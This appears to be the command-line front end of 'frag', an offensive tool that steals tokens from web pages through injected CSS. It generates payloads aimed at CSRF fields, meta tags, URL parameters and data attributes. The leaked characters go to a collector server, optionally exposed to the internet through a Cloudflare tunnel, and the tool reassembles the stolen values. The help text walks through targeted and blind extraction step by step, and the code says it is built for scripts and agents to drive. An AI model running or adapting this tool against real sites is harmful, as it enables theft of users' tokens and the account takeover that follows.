#!/usr/bin/env node
'use strict';

// Command-line interface, built for scripts and agents: no prompts, one JSON
// object on stdout, errors as JSON on stderr, and exit codes that say what
// happened. `frag serve` runs the same collector as `npm start`; every other
// command is a short-lived client of it, so the steps of an extraction can be
// separate commands. Payloads are megabytes, so they go to a file.

const fs = require('node:fs');
const path = require('node:path');
const { parseArgs } = require('node:util');
const P = require('../public/payload');
const B = require('../public/blind');

const EXIT = { ok: 0, error: 1, usage: 2, pending: 3, failed: 4 };
const DEFAULT_SERVER = 'http://127.0.0.1:3000';
const POLL_MS = 250;
// How long to keep trying a refused connection, so that a command run straight
// after `frag serve &` doesn't lose the race with it.
const CONNECT_MS = 2000;

const HELP = `frag - extract tokens from a page using only CSS

Usage: frag <command> [options]

Output is one JSON object on stdout; errors are {"error": ...} on stderr.
Run "frag serve" in the background first: the other commands talk to it.

Targeted mode (you know the element, the surrounding text and the length):
  1. frag payload --selector 'input[name="csrf"]' --length 40 --out p.html
  2. inject the contents of p.html into the target page
  3. frag token --wait 60

Blind mode, one injection (one field per kind, from a list of names):
  1. frag blind one-shot --out p.html
  2. inject p.html
  3. frag blind tokens --wait 60

Blind mode, two injections (several fields, any wordlist name):
  1. frag blind recon --out r.html        then inject r.html
  2. frag blind fields --wait 60
  3. frag blind extract --all --out p.html  then inject p.html
  4. frag blind tokens --wait 60

Commands:
  serve            Run the collector in the foreground
    --port N         Port (default 3000)
    --bind ADDR      Address to listen on (default: all interfaces)
    --tunnel         Also open a Cloudflare quick tunnel, and use its public
                     address in payloads, so that pages on other networks can
                     reach the collector. Needs cloudflared. It forwards requests
                     from the internet to this machine until serve stops, so get
                     the user's agreement first. Only the requests payloads make
                     are accepted, not the API these commands use. If the output
                     says "tunnelReachable": false, requests to it weren't arriving
                     yet: wait a minute, or restart serve for a new tunnel.
    --verbose        Log every hit to stderr

  payload          Configure targeted mode and write its payload
    --out FILE       Where to write it ("-": payload on stdout, JSON on stderr)
    --selector CSS   Selector for the element holding the token
    --length N       Exact token length
    --attr NAME      Attribute holding it (default: value for input, else href)
    --start TEXT     Known text just before the token (omit if it starts the value)
    --end TEXT       Known text just after the token (omit if it ends the value)
    --charset NAME   hex (default), alnum, base64 or base64url
    --window N       4 (hex default: accurate, ~1.4 MB) or 3 (hex: ~0.3 MB, more
                     candidates; the only size for other charsets)
    --exact          Charsets other than hex: match letter case exactly. ~4 MB
                     instead of ~1.6 MB, but far fewer candidates for tokens over
                     ~30 characters
    --host NAME      Inputs only: has (default) or sibling (smaller, but needs a
                     rendered next sibling)

  token            Show the targeted result
    --wait SECONDS   Wait up to this long for it

  blind one-shot   Write a payload that discovers and extracts in one injection
    --out FILE
    --targets LIST       input (default), meta, url, data
    --input-names LIST   Up to 8 names per kind; see "frag blind names"
    --meta-names LIST
    --url-names LIST
    --data-names LIST
    --url-kinds LIST     a (links, default), form (form actions)
    --url-charset NAME   Charset of URL parameter values (default hex)
    --url-window N       4 (hex default) or 3
    --url-exact          As --exact, for URL parameter values

  blind recon      Reset blind mode and write the discovery payload
    --out FILE
    --targets LIST       input, meta, url, data (default: all)

  blind fields     Show the fields recon discovered
    --wait SECONDS

  blind extract    Write the extraction payload for discovered fields
    --out FILE
    --all                Every field whose value fits a charset (max 8)
    --field KIND:NAME[:CHARSET]   Choose one field; repeatable. The charset
                         defaults to the detected one. URL parameters (kinds a
                         and form) can't be detected and default to hex.
    --window N           Window size for hex fields: 4 (default) or 3
    --exact              As for payload, for the fields that aren't hex

  blind tokens     Show the extracted tokens
    --wait SECONDS

  blind names      List the field names blind mode can look for

  status           Check the collector and show the targeted configuration
  reset            Forget everything collected and all blind mode fields

Options for every command except serve and blind names:
  --server URL     The collector's address from here
                   (default $FRAG_SERVER or ${DEFAULT_SERVER})
Options for every command that writes a payload:
  --collector URL  The collector's address from the browser rendering the
                   payload, if different (default: the tunnel's, if serve was
                   started with --tunnel)
  --drop-scheme    Leave "http:" or "https:" out of every URL, for a slightly smaller
                   payload (1-5%, up to 9% for 3-char hex). Only works if the target page uses the same scheme as
                   the collector, so never on a file:// page.

LIST is comma-separated. Values starting with "-" need "=": --end=-suffix

Results:
  "ambiguous": true means several tokens fit the leaked data equally well. The
  real one is probably in "candidates"; "token" is only the first of them.
  "failed" with "start" or "end" null means the text given to --start or --end
  didn't match; otherwise check --length and --charset.
  "caseUnresolved": true means the token is right except for its letter case.
  Writing a payload replaces that mode's previous configuration and results.
  Inject each payload into a freshly loaded page: browsers don't re-request
  an image URL the page has already loaded.

Exit codes: 0 success, 1 error, 2 bad usage, 3 no result yet (or --wait ran
out), 4 requests arrived but no token could be recovered.
`;

class CliError extends Error {
  constructor(message, code = EXIT.error) {
    super(message);
    this.code = code;
  }
}
const usage = message => new CliError(message, EXIT.usage);
const sleep = ms => new Promise(resolve => setTimeout(resolve, ms));

// --- option helpers ------------------------------------------------------------

const string = { type: 'string' };
const flag = { type: 'boolean' };
const CLIENT = { server: string };
const WRITER = { ...CLIENT, collector: string, 'drop-scheme': flag, out: string };
const WAITER = { ...CLIENT, wait: string };

function required(opts, name) {
  if (!opts[name]) throw usage(`--${name} is required`);
  return opts[name];
}

function oneOf(opts, name, allowed, fallback) {
  const value = opts[name] ?? fallback;
  if (!allowed.includes(value)) throw usage(`--${name} must be one of: ${allowed.join(', ')}`);
  return value;
}

function listOf(opts, name, allowed, fallback) {
  if (opts[name] === undefined) return fallback;
  const values = [...new Set(opts[name].split(',').map(s => s.trim()).filter(Boolean))];
  if (!values.length) throw usage(`--${name} is empty`);
  const unknown = values.filter(v => !allowed.includes(v));
  if (unknown.length) {
    const hint = name.endsWith('-names') ? 'see "frag blind names"' : `use: ${allowed.join(', ')}`;
    throw usage(`--${name}: unknown ${unknown.join(', ')} (${hint})`);
  }
  return values;
}

function integer(opts, name, min, max) {
  const value = Number(opts[name]);
  if (!/^\d+$/.test(opts[name]) || value < min || value > max) {
    throw usage(`--${name} must be a whole number from ${min} to ${max}`);
  }
  return value;
}

// The server quietly replaces a window size the charset doesn't offer; an
// explicit one is an error here instead.
function windowFor(opts, name, charset) {
  const { windows } = P.charsetOf(charset);
  if (opts[name] === undefined) return windows[0];
  const size = Number(opts[name]);
  if (!windows.includes(size)) throw usage(`--${name} must be ${windows.join(' or ')} for ${charset}`);
  return size;
}

// Hex is always matched exactly.
function exactFor(opts, name, charset) {
  if (opts[name] && charset === 'hex') throw usage(`--${name} is for charsets other than hex`);
  return Boolean(opts[name]);
}

function httpURL(value, name) {
  let url;
  try { url = new URL(value); } catch { /* reported below */ }
  // The collector URL lands in unquoted CSS url()s, with paths appended.
  if (!url || !/^https?:$/.test(url.protocol) || /[\s"'()\\<>?#]/.test(value)) {
    throw usage(`${name} must be an http(s) URL without a query, e.g. ${DEFAULT_SERVER}`);
  }
  return value.replace(/\/+$/, '');
}

const serverURL = opts => (opts.server === undefined
  ? httpURL(process.env.FRAG_SERVER || DEFAULT_SERVER, 'FRAG_SERVER')
  : httpURL(opts.server, '--server'));

// Checked before the server is touched, so bad usage never resets its state.
function outputOptions(opts) {
  const out = required(opts, 'out');
  const server = serverURL(opts);
  const collector = opts.collector === undefined ? null : httpURL(opts.collector, '--collector');
  return { out, server, collector, dropScheme: opts['drop-scheme'] };
}

// --- server access ---------------------------------------------------------------

async function api(server, route, body) {
  const init = body === undefined ? {} : {
    method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body),
  };
  const deadline = Date.now() + CONNECT_MS;
  let res;
  while (!res) {
    try {
      res = await fetch(server + route, init);
    } catch (e) {
      const code = e.cause && e.cause.code;
      if (code !== 'ECONNREFUSED' || Date.now() > deadline) {
        throw new CliError(`cannot reach the collector at ${server} (${code || e.message}); start it with "frag serve"`);
      }
      await sleep(100);
    }
  }
  const data = await res.json().catch(() => null);
  if (!data) throw new CliError(`${server}${route} answered ${res.status} without JSON; is that a frag collector?`);
  if (!res.ok) throw new CliError(data.error || `${server}${route} answered ${res.status}`);
  return data;
}

// Poll until `done(data)`, or once if --wait wasn't given.
async function poll(opts, route, done) {
  const server = serverURL(opts);
  const seconds = opts.wait === undefined ? 0 : integer(opts, 'wait', 1, 86400);
  const deadline = Date.now() + seconds * 1000;
  for (;;) {
    const data = await api(server, route);
    if (done(data) || Date.now() >= deadline) return data;
    await sleep(Math.min(POLL_MS, Math.max(0, deadline - Date.now())));
  }
}

// --- output ----------------------------------------------------------------------

const print = (data, stream = process.stdout) => stream.write(JSON.stringify(data, null, 2) + '\n');

async function writePayload({ out, server, collector, dropScheme }, generate, details) {
  collector ||= (await api(server, '/api/collector')).tunnel || server;
  if (dropScheme) collector = P.schemeRelative(collector);
  const css = generate(collector);
  const summary = { status: 'ok', out: out === '-' ? '-' : path.resolve(out), bytes: Buffer.byteLength(css), collector, ...details };
  if (out === '-') {
    process.stdout.write(css);
    print(summary, process.stderr);
  } else {
    fs.writeFileSync(out, css);
    print(summary);
  }
  return EXIT.ok;
}

// Says outright when `token` is only one of several answers.
const withAmbiguity = r => (r.status === 'ok' ? { ...r, ambiguous: Boolean(r.candidates) } : r);

// The parts of the server's config worth reporting. Its sample token is left
// out, as it could be mistaken for an extracted one.
const describeConfig = ({ selector, attribute, tokenLength, charset, windowSize, exact, tag, hostMode }) =>
  ({ selector, attribute, length: tokenLength, charset, window: windowSize, exact, ...(tag === 'input' && { host: hostMode }) });

// --- commands --------------------------------------------------------------------

async function serve(opts) {
  const { app, DEFAULT_PORT, listen, expose } = require('../server');
  const port = opts.port === undefined ? DEFAULT_PORT : integer(opts, 'port', 0, 65535);
  // The server logs with console.log, a line per hit; stdout is for JSON.
  console.log = opts.verbose ? console.error : () => {};
  const listener = await listen(app, port, opts.bind)
    .catch(e => { throw new CliError(`cannot listen: ${e.message}`); });
  let exposed;
  if (opts.tunnel) {
    try {
      exposed = await expose();
    } catch (e) {
      listener.close();
      throw new CliError(`no tunnel: ${e.message}`);
    }
  }
  const { address, family, port: actual } = listener.address();
  const any = ['::', '0.0.0.0'].includes(address);
  const host = any ? '127.0.0.1' : family === 'IPv6' ? `[${address}]` : address;
  print({ status: 'listening', url: `http://${host}:${actual}`, ...(exposed && { tunnel: exposed.url, tunnelReachable: exposed.reachable }), bind: address, pid: process.pid });
  return new Promise(resolve => listener.once('close', () => resolve(EXIT.ok)));
}

async function payload(opts) {
  const output = outputOptions(opts);
  const selector = required(opts, 'selector');
  required(opts, 'length');
  const charset = oneOf(opts, 'charset', Object.keys(P.CHARSETS), 'hex');
  const config = await api(output.server, '/api/config', {
    selector,
    attribute: opts.attr || (/^input(?![\w-])/i.test(selector) ? 'value' : 'href'),
    tokenName: 'token',
    startSelector: opts.start || '',
    endSelector: opts.end || '',
    tokenLength: integer(opts, 'length', 2, 1024),
    windowSize: windowFor(opts, 'window', charset),
    charset,
    exact: exactFor(opts, 'exact', charset),
    hostMode: oneOf(opts, 'host', ['has', 'sibling'], 'has'),
  });
  return writePayload(output, collector => P.generateCSS(config, collector), describeConfig(config));
}

async function token(opts) {
  const data = await poll(opts, '/api/token', d => d.status === 'ok' || d.settled);
  const { settled: failed, ...result } = data;
  print(failed ? { ...result, status: 'failed' } : withAmbiguity(result));
  return failed ? EXIT.failed : data.status === 'ok' ? EXIT.ok : EXIT.pending;
}

async function oneShot(opts) {
  const output = outputOptions(opts);
  const targets = listOf(opts, 'targets', B.TARGETS, ['input']);
  const namesFor = (target, wordlist, fallback) => {
    const name = `${target}-names`;
    if (opts[name] !== undefined && !targets.includes(target)) {
      throw usage(`--${name} needs "${target}" in --targets`);
    }
    const names = listOf(opts, name, wordlist, fallback);
    if (names.length > 8) throw usage(`--${name} takes at most 8 names`);
    return names;
  };
  const urlCharset = oneOf(opts, 'url-charset', Object.keys(P.CHARSETS), 'hex');
  const cfg = {
    targets,
    inputNames: namesFor('input', B.INPUT_NAMES, B.ONE_SHOT_INPUT_NAMES),
    metaNames: namesFor('meta', B.META_NAMES, B.ONE_SHOT_META_NAMES),
    urlNames: namesFor('url', B.URL_PARAMS, B.ONE_SHOT_URL_NAMES),
    dataNames: namesFor('data', B.DATA_ATTRS, B.ONE_SHOT_DATA_NAMES),
    urlKinds: listOf(opts, 'url-kinds', ['a', 'form'], ['a']),
    urlCharset,
    urlWindow: windowFor(opts, 'url-window', urlCharset),
    urlExact: exactFor(opts, 'url-exact', urlCharset),
  };
  const { fields } = await api(output.server, '/api/blind/one-shot', cfg);
  return writePayload(output, collector => B.generateOneShotCSS(fields, cfg, collector), {
    fields: fields.map(({ id, kind, names }) => ({ id, kind, names })),
  });
}

async function recon(opts) {
  const output = outputOptions(opts);
  const targets = listOf(opts, 'targets', B.TARGETS, B.TARGETS);
  // As in the UI, this also takes the server out of one-shot mode.
  await api(output.server, '/api/blind/reset');
  return writePayload(output, collector => B.generateReconCSS({ targets }, collector), { targets });
}

async function fields(opts) {
  const data = await poll(opts, '/api/recon', d => d.status === 'ok');
  print(data);
  return data.status === 'ok' ? EXIT.ok : EXIT.pending;
}

function pickField(spec, found) {
  const [kind, name, charset, ...rest] = spec.split(':');
  if (!kind || !name || rest.length) throw usage(`--field ${spec}: expected KIND:NAME[:CHARSET]`);
  if (charset !== undefined && !Object.hasOwn(P.CHARSETS, charset)) {
    throw usage(`--field ${spec}: charset must be one of: ${Object.keys(P.CHARSETS).join(', ')}`);
  }
  const field = found.find(f => f.kind === kind && f.name === name);
  if (!field) {
    throw usage(`--field ${spec}: recon did not find it (found: ${found.map(f => `${f.kind}:${f.name}`).join(', ') || 'nothing'})`);
  }
  if (!charset && field.charset === false) {
    throw usage(`--field ${spec}: its value fits no supported charset; add one (e.g. ${spec}:alnum) to try anyway`);
  }
  return { ...field, charset: charset || field.charset || 'hex' };
}

async function extract(opts) {
  const output = outputOptions(opts);
  if (Boolean(opts.all) === Boolean(opts.field)) throw usage('use either --all or one or more --field');
  const windowSize = windowFor(opts, 'window', 'hex');
  const found = await api(output.server, '/api/recon');
  if (found.status !== 'ok') {
    throw new CliError('no finished recon: inject the "frag blind recon" payload, then run "frag blind fields --wait 60"', EXIT.pending);
  }
  const specs = opts.all
    ? found.fields.filter(f => f.charset !== false).map(f => `${f.kind}:${f.name}`)
    : [...new Set(opts.field)];
  if (!specs.length) throw new CliError('recon found no fields that can be extracted', EXIT.failed);
  const picked = specs.map(spec => pickField(spec, found.fields));
  const configured = await api(output.server, '/api/blind', { fields: picked.map(f => ({ ...f, windowSize, exact: Boolean(opts.exact) })) });
  return writePayload(output, collector => B.generateBlindCSS(configured.fields, collector), {
    fields: configured.fields.map(({ windowSize: window, ...f }) => ({ ...f, window })),
  });
}

async function tokens(opts) {
  const data = await poll(opts, '/api/blind/tokens', d => d.status === 'ok');
  if (data.status !== 'ok') {
    print(data);
    return EXIT.pending;
  }
  const results = data.results.map(withAmbiguity);
  const recovered = results.some(r => r.status === 'ok');
  print({ status: recovered ? 'ok' : 'failed', results });
  return recovered ? EXIT.ok : EXIT.failed;
}

function names() {
  print({ input: B.INPUT_NAMES, meta: B.META_NAMES, url: B.URL_PARAMS, data: B.DATA_ATTRS });
  return EXIT.ok;
}

async function status(opts) {
  const server = serverURL(opts);
  const { tunnel } = await api(server, '/api/collector');
  print({ status: 'ok', server, tunnel, targeted: describeConfig(await api(server, '/config')) });
  return EXIT.ok;
}

async function reset(opts) {
  const server = serverURL(opts);
  await api(server, '/api/reset');
  await api(server, '/api/blind/reset');
  print({ status: 'ok' });
  return EXIT.ok;
}

const COMMANDS = {
  serve: [serve, { port: string, bind: string, tunnel: flag, verbose: flag }],
  payload: [payload, {
    ...WRITER, selector: string, length: string, attr: string, start: string, end: string,
    charset: string, window: string, exact: flag, host: string,
  }],
  token: [token, WAITER],
  'blind one-shot': [oneShot, {
    ...WRITER, targets: string, 'input-names': string, 'meta-names': string, 'url-names': string,
    'data-names': string, 'url-kinds': string, 'url-charset': string, 'url-window': string, 'url-exact': flag,
  }],
  'blind recon': [recon, { ...WRITER, targets: string }],
  'blind fields': [fields, WAITER],
  'blind extract': [extract, { ...WRITER, all: flag, field: { type: 'string', multiple: true }, window: string, exact: flag }],
  'blind tokens': [tokens, WAITER],
  'blind names': [names, {}],
  status: [status, CLIENT],
  reset: [reset, CLIENT],
};

async function main(argv) {
  if (!argv.length || argv[0] === 'help' || argv.includes('--help') || argv.includes('-h')) {
    process.stdout.write(HELP);
    return argv.length ? EXIT.ok : EXIT.usage;
  }
  const words = argv[0] === 'blind' ? 2 : 1;
  const name = argv.slice(0, words).join(' ');
  if (!Object.hasOwn(COMMANDS, name)) {
    throw usage(`unknown command "${name}"; use: ${Object.keys(COMMANDS).join(', ')} (see frag --help)`);
  }
  const [run, options] = COMMANDS[name];
  let values;
  try {
    ({ values } = parseArgs({ args: argv.slice(words), options, allowPositionals: false }));
  } catch (e) {
    throw usage(`${name}: ${e.message}`);
  }
  return run(values);
}

main(process.argv.slice(2)).then(
  code => { process.exitCode = code; },
  e => {
    print({ error: e.message }, process.stderr);
    process.exitCode = e instanceof CliError ? e.code : EXIT.error;
  },
);
